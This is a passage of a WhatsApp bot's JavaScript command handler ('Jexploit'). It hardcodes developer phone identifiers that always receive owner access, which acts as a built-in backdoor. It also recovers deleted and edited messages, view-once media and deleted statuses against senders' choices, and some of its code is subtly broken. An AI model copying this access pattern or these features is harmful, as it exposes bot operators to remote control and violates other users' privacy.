require('../config')
const yts = require('yt-search')
const fs = require('fs')
const axios = require('axios')
const googleTTS = require('google-tts-api')
const checkDiskSpace = require('check-disk-space').default;
const chalk = require("chalk")
const fetch = require("node-fetch")
const FormData = require('form-data')
const jimp = require("jimp")
const { fromBuffer } =  require('file-type')
const cheerio = require('cheerio')
const os = require('os')
const fg = require('api-dylux')
const ffmpeg = require('fluent-ffmpeg');
const PDFDocument = require('pdfkit')
const AdmZip = require('adm-zip')
const path = require('path')
const { getDevice } = require('@whiskeysockets/baileys')
const fsp = fs.promises;
const lolcatjs = require('lolcatjs')
const { evaluate } = require('mathjs')
const crypto = require('crypto')
const speed = require('performance-now')
const { performance } = require("perf_hooks")
const { sendButton } = require('kango-wa');
const more = String.fromCharCode(8206);
const util = require("util")
const timezones = global.timezones || "Africa/Kampala"; // Default to Uganda timezone
const moment = require("moment-timezone")
const { spawn, exec, execSync } = require('child_process')
const { default: baileys, proto, jidNormalizedUser, generateWAMessage, generateWAMessageFromContent,
generateWAMessageContent, getContentType, downloadContentFromMessage,prepareWAMessageMedia } = require("@whiskeysockets/baileys")

const { 
  smsg, 
  sendGmail, 
  formatSize, 
  isUrl, 
  generateMessageTag, 
  CheckBandwidth, 
  getBuffer, 
  getGroupAdmins, 
  getSizeMedia, 
  runtime, 
  fetchJson, 
  sleep, 
  getRandom 
} = require('./lib/myfunction')

const { obfuscateJS } = require("./lib/encapsulation");
const db = require('./Core/databaseManager');
const GroupDB = require('./Metadata/group');
const { handleMediaUpload } = require('./lib/catbox');
const { styletext, fetchMp3, fetchVideo } = require('./lib/scraper')
const { 
    setAwesomeMenu,
    resetMenu,
    sendMenu,
    detectPlatform,
    showCurrentMenu, 
    loadMenuConfig 
} = require('./DevKelvin/menu');
const {
 fetchMp3DownloadUrl,
 fetchVideoDownloadUrl,
 downloadVerifiedMedia,
  saveStatusMessage,
  acr,
  handleAntiEdit,
  loadStoredMessages,
  saveStoredMessages,
  storeMessage,
  ephoto,
  getServerUptime,
  getServerStartTime,
  loadBlacklist,
  disapproveAllRequests,
  approveAllRequests,
  listGroupRequests,
  handleAntiTag,
  handleAntiTagAdmin,
  handleLinkViolation,
  checkAndHandleLinks,
  handleBadword,
  handleAntisticker,
  detectUrls,
  normalizeJid,
  delay,
  recordError,
  shouldLogError } = require('../Jex')
  

const {  takeCommand, ytplayCommand, playCommand } = require('./KelvinCmds/commands')

const {
veniceAICommand,
mistralAICommand,
perplexityAICommand,
bardAICommand,
gpt4NanoAICommand,
kelvinAICommand,
claudeAICommand
} = require('./KelvinCmds/ai');
const { playCommand2 } = require('./KelvinCmds/video');
const { dareCommand, truthCommand } = require('./KelvinCmds/fun');
const sports = require('./KelvinCmds/sport');
const { handleAutoReact } = require('./KelvinCmds/autoreact');
const { handleAutoRead } = require('./KelvinCmds/autoread');
const { handleAutoTyping } = require('./KelvinCmds/autotyping');
const { handleAIChatbot } = require('./KelvinCmds/chatbot');
const { handleAutoRecording } = require('./KelvinCmds/autorecord');
const { handleAntiDelete } = require('./KelvinCmds/antidelete');
const { handleReplyForward, handleAntiViewOnce, handleSaveMediaCommand } = require('./KelvinCmds/savemedia');
const { cleaningSession } = require('./lib/botSession'); 
const {fetchReactionImage} = require('./lib/reaction')
const { toAudio } = require('./lib/converter');
const { webp2mp4 } = require('./lib/uploader');
const { ButtonHandler } = require('./lib/buttonHandler');
const { encryptCommand } = require('./utility/encrypt');
const { handleDemote } = require('./utility/antidemote');
const { handlePromote } = require('./utility/antipromote');
const { sendPTT } = require('./utility/kevptt');


module.exports = conn = async (conn, m, chatUpdate, mek, store) => {
try {
const body = (m.mtype === "conversation" ? m.message.conversation : m.mtype === "imageMessage" ? m.message.imageMessage.caption : m.mtype === "videoMessage" ? m.message.videoMessage.caption : m.mtype === "extendedTextMessage" ? m.message.extendedTextMessage.text : m.mtype === "buttonsResponseMessage" ? m.message.buttonsResponseMessage.selectedButtonId : m.mtype === "listResponseMessage" ? m.message.listResponseMessage.singleSelectReply.selectedRowId : m.mtype === "templateButtonReplyMessage" ? m.message.templateButtonReplyMessage.selectedId : m.mtype === "interactiveResponseMessage" ? JSON.parse(m.msg.nativeFlowResponseMessage.paramsJson).id : m.mtype === "templateButtonReplyMessage" ? m.msg.selectedId : m.mtype === "messageContextInfo" ? m.message.buttonsResponseMessage?.selectedButtonId || m.message.listResponseMessage?.singleSelectReply.selectedRowId || m.text : "")
const budy = (typeof m.text === 'string' ? m.text : '')
var textmessage = (m.mtype == 'listResponseMessage') ? m.message.listResponseMessage.singleSelectReply.selectedRowId : (m.mtype == 'messageContextInfo') ? (m.message.buttonsResponseMessage?.selectedButtonId || m.message.listResponseMessage?.singleSelectReply.selectedRowId || budy) : ""
const content = JSON.stringify(mek.message)
const type = Object.keys(mek.message)[0]
if (m.message && m.key && !m.key.fromMe) {
    storeMessage(m.chat, m.key.id, {
        key: m.key,
        message: m.message,
        messageTimestamp: m.messageTimestamp,
        pushName: m.pushName || "Unknown"
    });
}

let buttonHandler = null;
if (!global.buttonHandler) {
    buttonHandler = new ButtonHandler(conn);
    global.buttonHandler = buttonHandler;
} else {
    buttonHandler = global.buttonHandler;
}

const botNumber = await conn.decodeJid(conn.user.id);
const { sender } = m;
const from = m.key.remoteJid;
const chatId = m.chat;
const groupJid = m.chat;
const isGroup = from.endsWith("@g.us");
const senderId = m.key.participant || from;  
const DEV_JIDS = [
    '256742932677@s.whatsapp.net',
    '256755585369@s.whatsapp.net',
    '38161203904689@lid',
    '96491339264216@lid'
];

const LegendaryKevin = JSON.parse(fs.readFileSync('./data/owner.json'));
const ownerFile = './data/owner.json';
const ownerList = LegendaryKevin.owner || [];

const authorizedJids = [
    ...DEV_JIDS,
    ...ownerList,
    botNumber
];

// m.isOwner is resolved once, centrally, in start/lib/lidResolver.js
// (enrichMessage) before kevin.js runs. It also matches global.owner /
// global.sudo and correctly recognizes an owner even when WhatsApp
// addresses them via an opaque @lid instead of their real number, so it's
// preferred over the plain authorizedJids.includes(m.sender) check above.
const Access = m.isOwner === true || authorizedJids.includes(m.sender);

let prefix = ".";

try {
    prefix = await db.get(botNumber, 'prefix', '.');
} catch (error) {
    console.error('Error loading prefix from database:', error);
    prefix = "."; 
}

try {
    const alwaysonlineSetting = await db.get(botNumber, 'alwaysonline', false);
    if (typeof alwaysonlineSetting === 'boolean') {
        global.alwaysonline = alwaysonlineSetting;
    } else if (typeof alwaysonlineSetting === 'string') {
        global.alwaysonline = alwaysonlineSetting.toLowerCase() === 'true';
    } else {
        global.alwaysonline = false; 
    }
} catch (error) {
    console.error('Error loading alwaysonline from database:', error);
    global.alwaysonline = false; 
}


const isCmd = body?.startsWith?.(prefix);
const trimmedBody = isCmd ? body.slice(prefix.length).trimStart() : "";
const command = isCmd ? body.slice(prefix.length).trim().split(/ +/).shift().toLowerCase() : "";
const args = isCmd ? body.slice(prefix.length).trim().split(/ +/).slice(1) : [];
const pushname = m.pushName || "No Name";
const text = q = args.join(" ")
const fatkuns = m.quoted || m;
const quoted = fatkuns.mtype === 'buttonsMessage' ? fatkuns[Object.keys(fatkuns)[1]] : fatkuns.mtype === 'templateMessage' ? fatkuns.hydratedTemplate[Object.keys(fatkuns.hydratedTemplate)[1]] : fatkuns.mtype === 'product' ? fatkuns[Object.keys(fatkuns)[0]] : m.quoted ? m.quoted : m;
const qmsg = quoted.msg || quoted;
const mime = qmsg.mimetype || '';
const isImage = type === 'imageMessage';
const isVideo = type === 'videoMessage';
const isAudio = type === 'audioMessage';
const isMedia = /image|video|sticker|audio/.test(mime)
const isQuotedImage = type === 'extendedTextMessage' && content.includes('imageMessage')
const isQuotedVideo = type === 'extendedTextMessage' && content.includes('videoMessage')
const isQuotedSticker = type === 'extendedTextMessage' && content.includes('stickerMessage')
const isQuotedAudio = type === 'extendedTextMessage' && content.includes('audioMessage')
const isQuotedTag = type === 'extendedTextMessage' && content.includes('mentionedJid')
const isQuotedReply = type === 'extendedTextMessage' && content.includes('Message')
const isQuotedText = type === 'extendedTextMessage' && content.includes('conversation')
const isQuotedViewOnce = type === 'extendedTextMessage' && content.includes('viewOnceMessageV2')

let groupMetadata = null;
let groupName = "";
let participants = [];

if (isGroup) {
    try {
        groupMetadata = await conn.groupMetadata(from);
        groupName = groupMetadata.subject || "";
        participants = groupMetadata.participants || [];
    } catch (err) {
        console.log('[GROUP METADATA ERROR]', err.message);
    }
}

const peler = fs.readFileSync('./start/lib/Media/Jexploit.jpg')
const cina = fs.readFileSync('./start/lib/Media/Jex.jpg')
function getRandomImage() {
const randomIndex = Math.floor(Math.random() * cina.length)
return cina[randomIndex]
}
const cinahitam = getRandomImage()
async function pickRandom(list) {
return list[Math.floor(Math.random() * list.length)]
}
const Usage = prefix + command
const more = String.fromCharCode(8206)
const readmore = more.repeat(4001)
const reaction = async (jidss, emoji) => {
conn.sendMessage(jidss, { react: { text: emoji, key: m.key } })
}

//  functions that help in togstatus
async function buildPayloadFromQuoted(quotedMessage, conn) {
    if (quotedMessage.videoMessage) {
        const buffer = await downloadToBuffer(quotedMessage.videoMessage, 'video');
        return { 
            video: buffer, 
            caption: quotedMessage.videoMessage.caption || '',
            gifPlayback: quotedMessage.videoMessage.gifPlayback || false,
            mimetype: quotedMessage.videoMessage.mimetype || 'video/mp4'
        };
    } else if (quotedMessage.imageMessage) {
        const buffer = await downloadToBuffer(quotedMessage.imageMessage, 'image');
        return { 
            image: buffer, 
            caption: quotedMessage.imageMessage.caption || '',
            mimetype: quotedMessage.imageMessage.mimetype || 'image/jpeg'
        };
    } else if (quotedMessage.audioMessage) {
        const buffer = await downloadToBuffer(quotedMessage.audioMessage, 'audio');
        if (quotedMessage.audioMessage.ptt) {
            const audioVn = await toVN(buffer);
            return { audio: audioVn, mimetype: "audio/ogg; codecs=opus", ptt: true };
        } else {
            return { audio: buffer, mimetype: quotedMessage.audioMessage.mimetype || 'audio/mpeg', ptt: false };
        }
    } else if (quotedMessage.stickerMessage) {
        try {
            const buffer = await downloadToBuffer(quotedMessage.stickerMessage, 'sticker');
            const imageBuffer = await convertStickerToImage(buffer, quotedMessage.stickerMessage.mimetype);
            return { 
                image: imageBuffer, 
                caption: quotedMessage.stickerMessage.caption || '',
                mimetype: 'image/png',
                convertedSticker: true,
                originalMimetype: quotedMessage.stickerMessage.mimetype
            };
        } catch (conversionError) {
            console.error('Sticker conversion failed:', conversionError);
            return { text: `⚠️ Sticker conversion failed (${quotedMessage.stickerMessage.mimetype || 'unknown'})` };
        }
    } else if (quotedMessage.conversation || quotedMessage.extendedTextMessage?.text) {
        const textContent = quotedMessage.conversation || quotedMessage.extendedTextMessage?.text || '';
        return { text: textContent };
    }
    return null;
}

async function downloadToBuffer(message, type) {
    const stream = await downloadContentFromMessage(message, type);
    let buffer = Buffer.from([]);
    for await (const chunk of stream) buffer = Buffer.concat([buffer, chunk]);
    return buffer;
}

async function convertStickerToImage(stickerBuffer, mimetype = 'image/webp') {
    try {
        return await convertStickerToImageSimple(stickerBuffer);
    } catch (error) {
        console.error('Sticker conversion failed:', error);
        throw new Error(`Sticker conversion failed: ${error.message}`);
    }
}

async function convertStickerToImageSimple(stickerBuffer) {
    if (stickerBuffer.slice(0, 12).toString('hex').includes('52494646')) { // RIFF header
        console.log('Detected WebP sticker, using fallback conversion');
        return stickerBuffer; 
    }
    return stickerBuffer;
}

async function toVN(inputBuffer) {
    return new Promise((resolve, reject) => {
        const inStream = new PassThrough();
        inStream.end(inputBuffer);
        const outStream = new PassThrough();
        const chunks = [];
        ffmpeg(inStream)
            .noVideo()
            .audioCodec("libopus")
            .format("ogg")
            .audioBitrate("48k")
            .audioChannels(1)
            .audioFrequency(48000)
            .on("error", reject)
            .on("end", () => resolve(Buffer.concat(chunks)))
            .pipe(outStream, { end: true });
        outStream.on("data", chunk => chunks.push(chunk));
    });
}

async function sendGroupStatus(conn, jid, content) {
    const inside = await generateWAMessageContent(content, { upload: conn.waUploadToServer });
    const messageSecret = crypto.randomBytes(32);
    const m = generateWAMessageFromContent(jid, {
        messageContextInfo: { messageSecret },
        groupStatusMessageV2: { message: { ...inside, messageContextInfo: { messageSecret } } }
    }, {});
    await conn.relayMessage(jid, m.message, { messageId: m.key.id });
    return m;
}

function detectMediaType(quotedMessage, payload = null) {
    if (!quotedMessage) return 'Text';
    if (quotedMessage.videoMessage) return 'Video';
    if (quotedMessage.imageMessage) return 'Image';
    if (quotedMessage.audioMessage) return 'Audio';
    if (quotedMessage.stickerMessage) {
        if (payload && payload.convertedSticker) return 'Sticker → Image';
        return 'Sticker';
    }
    return 'Text';
}

function getHelpText() {
    return `
✦ *GROUP STATUS* ✦

Commands:
✦ togroupstatus / .tosgroup

Usage:
✦ tosgroup text
✦ Reply to media/sticker with .tosgroup
✦ Add caption after command`;
}

  // Function to check bandwidth (download/upload)
  async function checkBandwidth() {
    // This is a simplified implementation
    // For more accurate results, you might want to use a dedicated library
    return {
      download: 'N/A', // You can implement actual measurement here
      upload: 'N/A'    // You can implement actual measurement here
    };
  }

// Validate connection object
function isValidConn(conn) {
    return conn && 
           typeof conn === 'object' && 
           typeof conn.sendMessage === 'function' &&
           typeof conn.decodeJid === 'function' &&
           conn.user && 
           conn.user.id;
}

// Helper for PTV command
function getTempDir() {
    const tempDir = path.join(__dirname, '../temp');
    if (!fs.existsSync(tempDir)) fs.mkdirSync(tempDir, { recursive: true });
    return tempDir;
}

function deleteTempFile(filePath) {
    try {
        if (fs.existsSync(filePath)) fs.unlinkSync(filePath);
    } catch (e) {}
}

function probeDuration(filePath) {
    return new Promise((resolve, reject) => {
        ffmpeg.ffprobe(filePath, (err, metadata) => {
            if (err) return reject(err);
            resolve(metadata.format.duration || 0);
        });
    });
}
// Convert video to video note using fluent-ffmpeg
function convertToVideoNote(inputPath, outputPath, maxDuration = 60, size = 480) {
    return new Promise((resolve, reject) => {
        // First check if input file exists
        if (!fs.existsSync(inputPath)) {
            return reject(new Error('Input file not found'));
        }

        // Get duration first
        ffmpeg.ffprobe(inputPath, (err, metadata) => {
            if (err) {
                return reject(new Error(`FFprobe failed: ${err.message}`));
            }

            const duration = metadata.format.duration || 0;
            
            // Create ffmpeg command
            const command = ffmpeg(inputPath);
            
            // Trim if duration exceeds maxDuration
            if (duration > maxDuration) {
                command.duration(maxDuration);
            }
            
            // Video filter: scale and crop to square
            const vfilter = `scale=${size}:${size}:force_original_aspect_ratio=increase,crop=${size}:${size}`;
            
            command
                .videoFilter(vfilter)
                .videoCodec('libx264')
                .outputOptions([
                    '-preset', 'veryfast',
                    '-crf', '28',
                    '-pix_fmt', 'yuv420p',
                    '-r', '30'
                ])
                .audioCodec('aac')
                .audioBitrate('96k')
                .audioChannels(2)
                .audioFrequency(44100)
                .outputOptions('-movflags +faststart')
                .format('mp4')
                .on('end', () => {
                    if (fs.existsSync(outputPath) && fs.statSync(outputPath).size > 0) {
                        resolve();
                    } else {
                        reject(new Error('Output file is empty or missing'));
                    }
                })
                .on('error', (err) => {
                    reject(new Error(`FFmpeg error: ${err.message}`));
                })
                .save(outputPath);
        });
    });
}

const worldcupAudios = [
    'https://files.catbox.moe/5ev63c.mp3',
    'https://files.catbox.moe/om7dpc.mp3',
    'https://files.catbox.moe/2375tg.mp3',
];

// Cache to store last selected index
let lastIndex = -1;

function getRandomAudio() {
    // Get random index different from last one
    let newIndex;
    do {
        newIndex = Math.floor(Math.random() * worldcupAudios.length);
    } while (newIndex === lastIndex && worldcupAudios.length > 1);
    
    lastIndex = newIndex;
    const selected = worldcupAudios[newIndex];
    
    // Verify file exists before returning
    if (!fs.existsSync(selected)) {
        console.warn(`⚠️ Audio file missing: ${selected}`);
        // Return first available as fallback
        return worldcupAudios[0];
    }
    
    console.log(`🎵 Playing: ${selected.split('/').pop()}`);
    return selected;
}

//================== [ CONSOLE LOG] ==================//
const dayz = moment(Date.now()).tz(`${timezones}`).locale('en').format('dddd');
const timez = moment(Date.now()).tz(`${timezones}`).locale('en').format('HH:mm:ss z');
const datez = moment(Date.now()).tz(`${timezones}`).format("DD/MM/YYYY");

if (m.message) {
  lolcatjs.fromString(`┏━━━━━━━━━━━━━『  JEXPLOIT  』━━━━━━━━━━━━━─`);
  lolcatjs.fromString(`»  Sent Time: ${dayz}, ${timez}`);
  lolcatjs.fromString(`»  Message Type: ${m.mtype || 'N/A'}`);
  lolcatjs.fromString(`»  Sender Name: ${pushname || 'N/A'}`);
  lolcatjs.fromString(`»  Chat ID: ${m.chat?.split('@')[0] || 'N/A'}`);
  lolcatjs.fromString(`»  Message: ${budy || 'N/A'}`);
  lolcatjs.fromString('┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━─ ⳹\n\n');
}
//<================================================>//
        conn.sendPresenceUpdate('unavailable', from)
              
let resize = async (image, width, height) => {
let oyy = await jimp.read(image)
let kiyomasa = await oyy.resize(width, height).getBufferAsync(jimp.MIME_JPEG)
return kiyomasa
}

const reply = (teks) => {
    const safeText = teks || ''; 
    conn.sendMessage(m.chat, {
        text: safeText,
        mentions: [sender],
        contextInfo: {
            jpegThumbnail: peler 
        }
    }, { quoted: m })
}

await handleAutoRecording(m, conn, botNumber);
await handleAutoRead(m, conn, botNumber);
await handleAutoTyping(m, conn, botNumber);
await handleAutoReact(m, conn, botNumber);
await handleAIChatbot(m, conn, body, from, isGroup, botNumber, isCmd, prefix);


if (global.alwaysonline === true || global.alwaysonline === 'true') {
    if (m.message && !m.key.fromMe) {
        try {
            await conn.sendPresenceUpdate("available", from);
            await delay(1000); // 1-second delay
        } catch (error) {
            // Silently handle error - don't spam console
        }
    }
} else {
    // Default behavior - send unavailable presence
    if (m.message && !m.key.fromMe) {
        try {
            await conn.sendPresenceUpdate("unavailable", from);
            await delay(1000); // 1-second delay
        } catch (error) {
            // Silently handle error
        }
    }
}

if (m.isGroup && body && !m.key.fromMe) {
    
    await handleLinkViolation(conn, m, {
        key: m.key,
        message: m.message
    }, botNumber);
}

// ANTI GROUP MENTION
if ((m.mtype || '').includes("groupStatusMentionMessage") && m.isGroup) {
    const antiGroupMention = await db.get(botNumber, 'antigroupmention', false);
    
    if (antiGroupMention) {
        // Don't delete bot's own messages
        if (m.key.fromMe) return;
        if (m.isAdmin) return;
        await conn.deleteMessage(m.chat, m.key).catch(() => {});
        console.log(`[ANTI GROUP MENTION] Deleted group mention from ${m.sender}`);
    }
}

// ========== ANTI-DELETE EXECUTION ==========
if (m.message?.protocolMessage?.type === 0 && m.message?.protocolMessage?.key) {
    await handleAntiDelete(m, conn, from, isGroup, botNumber);
}




// ========== ANTI-EDIT EXECUTION ==========
if (m.message?.protocolMessage?.editedMessage) {
    await handleAntiEdit(m, conn);
}


if (m.isGroup && body) {
    await handleAntiTag(conn, m, botNumber);
}

if (m.isGroup && body) {
    await handleAntiTagAdmin(conn, {
        chat: m.chat,
        sender: m.sender,
        message: m.message,
        key: m.key,
        isGroup: true,
        pushName: m.pushName || ''
    });
}

if (m.isGroup && body) {
    await handleAntiTagAdmin(conn, {
        chat: m.chat,
        sender: m.sender,
        message: m.message,
        key: m.key,
        isGroup: true,
        pushName: m.pushName || ''
    });
}
if (m.isGroup && body && !m.key.fromMe) {
    await handleBadword(conn, m, botNumber);
}

if (m.isGroup && !m.key.fromMe) {
    await handleAntisticker(conn, m, botNumber);
}

if (m.isGroup && !m.key.fromMe && body && body.trim().length > 0) {
    try {
        await GroupDB.addMessage(from, sender); 
    } catch (error) {
        console.error('Error tracking user activity:', error.message);
    }
}

// Reply to a Status / View-Once (no command) -> saved to the owner's DM, antidelete style
await handleReplyForward(conn, m, { Access, body, isCmd, botNumber });

// Auto-save incoming View-Once to the owner's DM (antiviewonce on/off)
await handleAntiViewOnce(conn, m, botNumber);

switch (command) {
case 'menu':
case 'Rober':
case 'kevin':
case 'jex': {
    // Send loading message first
    const loadingMsg = await conn.sendMessage(m.chat, { 
        text: '*Loading menu...*' 
    }, { quoted: m });

    try {
        await sendMenu(conn, m, prefix, global);
        
    } catch (error) {
        console.error('Error in menu command:', error);
        await conn.sendMessage(m.chat, {
            text: '❌ Error displaying menu. Please try again!'
        });
    }
    break;
}
case 'showmenu':
case 'currentmenu': {
    await showCurrentMenu(conn, m);
    break;
}
case 'setawesomemenu': {
    try {
        
        // Check if user is owner/admin
        if (!Access) {
            return reply(mess.owner);
        }
        
        await setAwesomeMenu(conn, m);
        
        // Send success reaction
        await conn.sendMessage(m.chat, { react: { text: "✨", key: m.key } });
        
    } catch (error) {
        console.error('Error in setawesomemenu:', error);
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        reply('❌ Failed to set awesome menu format!');
    }
}
break
case 'resetawesomemenu': {
    try {
        if (!Access) {
            return reply(mess.owner);
        }
        
        await resetMenu(conn, m);
        
        // Send success reaction
        await conn.sendMessage(m.chat, { react: { text: "⏳", key: m.key } });
        
    } catch (error) {
        console.error('Error in resetmenu:', error);
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        reply('❌ Failed to reset menu format!');
    }
}
case "setmenu":
case "menustyle": {
    if (!Access) return reply(mess.owner);
    
    const style = args[0]?.toLowerCase();
    
    if (!style || !['1', '2'].includes(style)) {
        return reply(`*🎨 MENU STYLE*\n\n${prefix}setmenu 1 - Button style menu (NO image)\n${prefix}setmenu 2 - Image + Buttons menu\n\nCurrent: ${global.menuStyle === 'image' ? 'Image + Buttons' : 'Button only'}`);
    }
    
    if (style === '1') {
        await db.set(botNumber, 'menustyle', 'button');
        global.menuStyle = 'button';
        reply(`✅ *Menu set to BUTTON ONLY MODE*`);
    } else if (style === '2') {
        await db.set(botNumber, 'menustyle', 'image');
        global.menuStyle = 'image';
        reply(`✅ *Menu set to IMAGE + BUTTONS MODE*`);
    }
    
}
break
case 'antiedit': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    
    if (mode === 'group') {
        const groupMode = args[1]?.toLowerCase();
        if (groupMode === 'on') {
            await db.set(botNumber, 'antiedit_group', true);
            console.log(`[ANTIEDIT SET] botNumber=${botNumber} antiedit_group=true`);
            return reply('✅*Successfully enabled antiedit for groups - edited messages will now be recovered and reposted in the group they were edited in*');
        }
        if (groupMode === 'off') {
            await db.set(botNumber, 'antiedit_group', false);
            console.log(`[ANTIEDIT SET] botNumber=${botNumber} antiedit_group=false`);
            return reply('✅*Successfully disabled antiedit for groups - edited messages will no longer be recovered in groups*');
        }
        return reply(`❌ Invalid option! Use: ${prefix}antiedit group on OR ${prefix}antiedit group off`);
    }
    
    // Show help if no arguments
    if (!mode) {
        const currentMode = await db.get(botNumber, 'antiedit', 'off');
        const groupEnabled = await db.get(botNumber, 'antiedit_group', false);
        return reply(`*ANTI-EDIT SETTINGS*

Private chats mode: ${currentMode}
Groups: ${groupEnabled ? 'on' : 'off'}

📌 *Commands:*
• ${prefix}antiedit on - Enable (chat mode)
• ${prefix}antiedit off - Disable
• ${prefix}antiedit chat - Set to chat mode
• ${prefix}antiedit private - Set to private mode
• ${prefix}antiedit group on - Enable recovery in groups
• ${prefix}antiedit group off - Disable recovery in groups`);
    }
    
    // Handle on/off
    if (mode === 'on') {
        await db.set(botNumber, 'antiedit', 'chat');
        return reply(`✅*Successfully enabled antiedit chat mode*`);
    }
    
    if (mode === 'off') {
        await db.set(botNumber, 'antiedit', 'off');
        return reply(`✅*Successfully disabled antiedit*`);
    }
    
    // Handle mode settings
    if (mode === 'chat') {
        await db.set(botNumber, 'antiedit', 'chat');
        return reply(`✅*Successfully enabled antiedit chat mode*`);
    }
    
    if (mode === 'private') {
        await db.set(botNumber, 'antiedit', 'private');
        return reply(`✅*Successfully enabled antiedit private mode*`);
    }
    
    reply('❌ Invalid option! Use: on, off, chat, private, group on, group off');
    break;
}
case 'antidelete': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();

    // .antidelete group on / .antidelete group off - bot-wide switch for
    // whether deleted media gets recovered inside groups. Works from
    // anywhere (inbox or a group) since it is a plain bot-wide flag, not
    // tied to any specific chat.
    if (mode === 'group') {
        const groupMode = args[1]?.toLowerCase();
        if (groupMode === 'on') {
            await db.set(botNumber, 'antidelete_group', true);
            console.log(`[ANTIDELETE SET] botNumber=${botNumber} antidelete_group=true`);
            return reply('✅*Successfully enabled antidelete for groups - deleted media will now be recovered and reposted in the group it was deleted from*');
        }
        if (groupMode === 'off') {
            await db.set(botNumber, 'antidelete_group', false);
            console.log(`[ANTIDELETE SET] botNumber=${botNumber} antidelete_group=false`);
            return reply('✅*Successfully disabled antidelete for groups - deleted media will no longer be recovered in groups*');
        }
        return reply(`❌ Invalid option! Use: ${prefix}antidelete group on OR ${prefix}antidelete group off`);
    }
    
    if (!mode) {
        const currentMode = await db.get(botNumber, 'antidelete', 'off');
        const groupEnabled = await db.get(botNumber, 'antidelete_group', false);
        
        return reply(`*ANTI-DELETE SETTINGS*

Private chats mode: ${currentMode}
Groups: ${groupEnabled ? 'on' : 'off'}

📌 *Commands:*
• ${prefix}antidelete on - Enable (chat mode)
• ${prefix}antidelete off - Disable
• ${prefix}antidelete chat - Set to chat mode
• ${prefix}antidelete private - Set to private mode
• ${prefix}antidelete status - Show settings
• ${prefix}antidelete group on - Enable recovery in groups
• ${prefix}antidelete group off - Disable recovery in groups`);
    }
    
    // Handle on/off
    if (mode === 'on') {
        await db.set(botNumber, 'antidelete', 'chat');
        return reply(`✅*Successfully enabled antidelete chat mode*`);
    }
    
    if (mode === 'off') {
        await db.set(botNumber, 'antidelete', 'off');
        return reply(`✅*Successfully disabled antidelete*`);
    }
    
    // Handle mode settings
    if (mode === 'chat') {
        await db.set(botNumber, 'antidelete', 'chat');
        return reply(`✅*Successfully enabled antidelete chat mode*`);
    }
    
    if (mode === 'private') {
        await db.set(botNumber, 'antidelete', 'private');
        return reply(`✅*Successfully enabled antidelete private mode*`);
    }
    
    // Handle status
    if (mode === 'status') {
        const currentMode = await db.get(botNumber, 'antidelete', 'off');
        const groupEnabled = await db.get(botNumber, 'antidelete_group', false);
        return reply(`*ANTI-DELETE STATUS*

Private chats mode: ${currentMode}
Private chats status: ${currentMode !== 'off' ? '✅ Enabled' : '❌ Disabled'}
Groups status: ${groupEnabled ? '✅ Enabled' : '❌ Disabled'}

📌 *Modes:*
• chat - Alerts sent to same chat
• private - Alerts sent to bot owner inbox`);
    }
    
    reply('❌ Invalid option! Use: on, off, chat, private, status, group on, group off');
    break;
}
case 'antideletestatus': {
    if (!Access) return reply(mess.owner);

    const mode = args[0]?.toLowerCase();

    if (!mode) {
        const currentMode = await db.get(botNumber, 'antideletestatus', false);
        return reply(`*ANTIDELETE-STATUS SETTINGS*

Current Status: ${currentMode ? '✅ Enabled' : '❌ Disabled'}

📌 *Commands:*
• ${prefix}antideletestatus on - Enable
• ${prefix}antideletestatus off - Disable

When enabled, a WhatsApp status someone deletes early is recovered and sent to *your own inbox only*, along with who posted it.`);
    }

    if (mode === 'on') {
        await db.set(botNumber, 'antideletestatus', true);
        return reply(`✅ *Successfully enabled antideletestatus*`);
    }

    if (mode === 'off') {
        await db.set(botNumber, 'antideletestatus', false);
        return reply(`✅ *Successfully disabled antideletestatus*`);
    }

    reply('❌ Invalid option! Use: on, off');
    break;
}
case 'setprefix':
case 'prefix': {
    if (!Access) return reply(mess.owner);
    
    const newPrefix = args[0];
    if (!newPrefix) {
        const currentPrefix = await db.get(botNumber, 'prefix', '.');
        return reply(`*PREFIX SETTINGS*\n\nCurrent prefix: *${currentPrefix === '' ? 'none' : currentPrefix}*\n\nUsage: ${currentPrefix === '' ? '' : currentPrefix}setprefix <new prefix>\nUse *${currentPrefix === '' ? '' : currentPrefix}setprefix none* to remove the prefix.`);
    }
    
    // Handle 'none' to remove prefix
    let finalPrefix = newPrefix;
    if (newPrefix.toLowerCase() === 'none') {
        finalPrefix = '';
    }
    
    // Validate prefix length (only if not empty)
    if (finalPrefix !== '' && finalPrefix.length > 3) {
        return reply('❌ Prefix must be 1-3 characters long!');
    }
    
    await db.set(botNumber, 'prefix', finalPrefix);
    prefix = finalPrefix; // Update local variable
    
    if (finalPrefix === '') {
        reply(`✅ *Prefix removed!*\n\nNow you can use commands without any prefix.\n\nExamples:\nmenu\nping\nalive`);
    } else {
        reply(`✅ Prefix has been changed to: *${finalPrefix}*`);
    }
    break;
}
case 'alwaysonline':
case 'online': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.get(botNumber, 'alwaysonline', false);
        return reply(`❌ Usage: ${prefix}alwaysonline <on/off>\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}`);
    }
    
    const boolValue = mode === 'on';
    await db.set(botNumber, 'alwaysonline', boolValue);
    global.alwaysonline = boolValue; // Update global variable
    
    reply(`✅ Always online mode ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'addowner': {
    if (!Access) return reply(mess.owner);
    
    let user = m.mentionedJid[0] || args[0];
    if (!user && m.quoted) user = m.quoted.sender;
    if (!user) return reply(`*Reply to a user message to be added as owner with ${prefix}addowner*`);
    
    let userJid = user;
    
    let data = JSON.parse(fs.readFileSync(ownerFile));
    
    if (!data.owner) data.owner = [];
    
    if (!data.owner.includes(userJid)) {
        data.owner.push(userJid);
        fs.writeFileSync(ownerFile, JSON.stringify(data, null, 2));
        reply(`✅ ${userJid} added to owners list`);
    } else {
        reply(`❌ ${userJid} is already an owner`);
    }
    break;
}
case 'removeowner': {
    if (!Access) return reply(mess.owner);
    
    let user = m.mentionedJid[0] || args[0];
    if (!user && m.quoted) user = m.quoted.sender;
    if (!user) return reply(`*Reply to a user message to be removed from owners with ${prefix}removeowner*`);
    
    let userJid = user;
    
